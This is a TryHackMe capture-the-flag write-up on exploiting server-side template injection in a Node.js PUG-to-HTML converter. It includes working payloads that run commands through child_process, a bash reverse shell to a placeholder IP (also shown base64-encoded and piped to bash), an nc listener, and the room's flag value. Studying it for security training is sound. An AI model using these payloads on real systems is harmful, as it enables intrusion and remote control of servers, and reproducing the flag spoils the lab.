---
tags:
  - CTF
  - TryHackMe
  - writeup
  - jade
  - nodejs
  - pug
  - rce
  - ssti
  - template-injection
  - web
difficulty: Medium
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
---

# Templates — TryHackMe

## Summary
A Node.js web app on port 5000 running a **PUG to HTML converter**. User input is passed directly to the PUG template engine without sanitization — enabling SSTI. Single flag, no privesc required. Achieve RCE via PUG's `#{}` expression syntax and read the flag.

---

## Flag

| Flag | Value |
|---|---|
| Flag | `flag{3cfca66f3611059a0dfbc4191a0803b2}` |

---

## Enumeration
```bash
nmap -sVC -T4 <IP>
# Port 5000/tcp — Node.js/Express web server

# Browse to http://<IP>:5000
# PUG to HTML Converter — text area input, converts PUG template to HTML
```

---

## Step 1 — Confirm SSTI

PUG (formerly Jade) uses `#{}` for JavaScript expression interpolation.

```pug
p #{3*3}
```

Submit this as the template input. If the output shows `9` instead of the literal string `#{3*3}`, SSTI is confirmed.

```html
<!-- Expected vulnerable output -->
<p>9</p>
```

> [!tip] Always Test Math First
> `#{3*3}` returning `9` confirms both the vulnerability and the template engine in one request. No need for complex payloads until basic expression evaluation is verified.

---

## Step 2 — RCE via PUG SSTI

> [!warning] PUG #{} is Equivalent to eval()
> Any JavaScript expression inside `#{}` runs server-side with no sandbox. `require('child_process')` is fully accessible -- SSTI in PUG is immediately critical.

PUG's `#{}` executes arbitrary JavaScript. Use Node.js's `require('child_process')` to run system commands.

```pug
p #{require('child_process').execSync('id').toString()}
```

Response should show:
```
uid=1000(user) gid=1000(user) groups=...
```

### Read the flag

```pug
p #{require('child_process').execSync('cat /flag.txt').toString()}
```

Or find the flag first:

```pug
p #{require('child_process').execSync('find / -name flag* 2>/dev/null').toString()}
```

---

## Step 3 — Reverse Shell (optional)

```bash
nc -lvnp 4444
```

```pug
p #{require('child_process').execSync('bash -c "bash -i >& /dev/tcp/<YOUR_IP>/4444 0>&1"')}
```

> [!note] Base64 Encoding for Template Payloads
> Special characters (`>`, `&`, `/`, `|`) often break URL encoding or template parsing. Base64-encode the payload and decode with `base64 -d | bash` as a standard bypass.

Or base64-encode the reverse shell to avoid special character issues:

```bash
# On Kali — encode the payload
echo 'bash -i >& /dev/tcp/<YOUR_IP>/4444 0>&1' | base64
# Output: YmFzaCAtaSA+Ji...

# PUG payload using the b64 encoded shell
```

```pug
p #{require('child_process').execSync('echo YmFzaCAtaSA+JiAvZGV2L3RjcC88WU9VUl9JUD4vNDQ0NCAwPiYxCg== | base64 -d | bash')}
```

---

## Attack Chain Summary

```
Port 5000 — PUG template converter
  → Submit #{3*3} → output is 9 → SSTI confirmed
  → #{require('child_process').execSync('cat /flag.txt').toString()}
  → flag{3cfca66f3611059a0dfbc4191a0803b2}
```

---

## Key Concepts

**SSTI in PUG/Jade (Node.js)**
PUG uses `#{}` to evaluate JavaScript expressions at render time. If user input is passed directly to the template without escaping, any JS expression inside `#{}` executes server-side. Since Node.js has access to `child_process`, SSTI in PUG is a direct path to OS command execution.

**Template engine expression syntax quick reference**

| Engine | Expression syntax | Language |
|---|---|---|
| Jinja2 | `{{7*7}}` | Python |
| Twig | `{{7*7}}` | PHP |
| PUG/Jade | `#{7*7}` | JavaScript (Node.js) |
| Velocity | `${7*7}` | Java |
| Freemarker | `${7*7}` | Java |
| ERB | `<%= 7*7 %>` | Ruby |
| Smarty | `{7*7}` | PHP |

**Detection approach**
Always test with a math expression first (`{{7*7}}`, `#{7*7}`, etc.). If the output evaluates to `49` instead of the literal string, the engine is confirmed and you know the syntax. Then escalate to OS commands using the appropriate engine's code execution primitives.

**base64 encoding for shell payloads**
Special characters in shell commands (`>`, `&`, `/`, `|`) often break URL encoding or cause parse errors in template inputs. Encoding the payload as base64 and decoding with `base64 -d | bash` is the standard bypass.

---

## Tools

| Tool | Purpose |
|---|---|
| Browser / curl | Submit template payloads |
| `tplmap` | Automated SSTI detection and exploitation |
| `nc` | Reverse shell listener |

---

## Lessons Learned

1. **Never pass user input directly to a template engine.** The entire SSTI class of vulnerabilities exists because developers use `render(template=user_input)` instead of `render(template, data={'input': user_input})`. User input should always be data, never template code.

2. **PUG's `#{}` is equivalent to `eval()`.** Any JS expression runs. No sandbox, no restriction — `require('child_process')` is fully accessible. SSTI in PUG is immediately critical.

3. **Use the math test first.** `#{3*3}` returning `9` is unambiguous — it confirms both vulnerability and engine type in one request. No need to throw complex payloads at a target until basic expression evaluation is confirmed.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| `netcat` | Reverse shell listener / networking |
| `curl` | HTTP requests / API interaction |

---

*TryHackMe — Templates | Pwned*
